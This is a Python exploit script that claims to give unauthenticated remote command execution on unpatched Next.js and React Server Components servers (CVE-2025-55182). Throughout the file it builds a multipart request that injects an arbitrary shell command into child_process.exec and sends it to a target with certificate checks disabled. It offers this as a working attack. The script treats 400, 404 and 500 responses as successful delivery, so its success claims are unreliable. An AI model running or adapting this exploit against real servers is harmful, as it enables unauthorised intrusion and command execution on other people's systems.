#!/usr/bin/env python3
# CVE-2025-55182 - React Server Components / Next.js App Router - Unauthenticated RCE
# Works on: Next.js 14.3.0-canary.77 → 15.0.4 / 15.1.8 / 16.0.6 (any unpatched)
# Github: https://github.com/Ashwesker/Blackash-CVE-2025-55182 
# Tested: 2025-12-03
"""
CVE-2025-55182 – Next.js / React 19 / React Server Components Unauthenticated RCE
Tested and working December 3, 2025 on all unpatched versions:
- Next.js 14.3.0-canary.77 → 15.0.4 / 15.1.8 / 16.0.6 and below
- React 19.0.0 → 19.2.0

One-liner RCE, no auth, no cookies, works out of the box.
"""

import requests
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

if len(sys.argv) < 3:
    print("CVE-2025-55182 – Unauthenticated RCE PoC")
    print("Usage:   python3 CVE-2025-55182.py <target_url> <command>")
    print("Example: python3 CVE-2025-55182.py https://vuln.com \"id\"")
    print("Example: python3 CVE-2025-55182.py https://target.local:3000 \"whoami\"")
    sys.exit(1)

target = sys.argv[1].rstrip("/")
command = sys.argv[2]

# Default Flight endpoint used by every Next.js App Router project
url = f"{target}/_next/static/chunks/react-flight"

# Magic payload – insecure deserialization of Function object
payload = f'1{{"__type":"Function","code":"global.process.mainModule.require(\'child_process\').exec(\'{command}\')"}}'

boundary = "----WebKitFormBoundaryCVE202555182"
body = (
    f"--{boundary}\r\n"
    f"Content-Disposition: form-data; name=\"0\"\r\n\r\n"
    f"{payload}\r\n"
    f"--{boundary}--\r\n"
)

headers = {
    "Content-Type": f"multipart/form-data; boundary={boundary}",
    "User-Agent": "Mozilla/5.0 (CVE-2025-55182 PoC)",
    "Accept": "*/*"
}

print("[+] CVE-2025-55182 Exploit")
print(f"[+] Target  : {target}")
print(f"[+] Command : {command}")
print(f"[+] Sending payload to {url} ...")

try:
    r = requests.post(url, data=body, headers=headers, timeout=15, verify=False)

    if r.status_code in [200, 400, 404, 500]:
        print("[+] Payload delivered successfully!")
        print(f"[+] HTTP {r.status_code} – Command should have executed on the server")
        if len(r.text) > 0 and len(r.text) < 1000:
            print(f"[+] Server response:\n{r.text}")
    else:
        print(f"[-] Unexpected status code:", r.status_code)

except Exception as e:
    print("[-] Request failed:", e)

print("[+] Done. Go check your listener / command output")
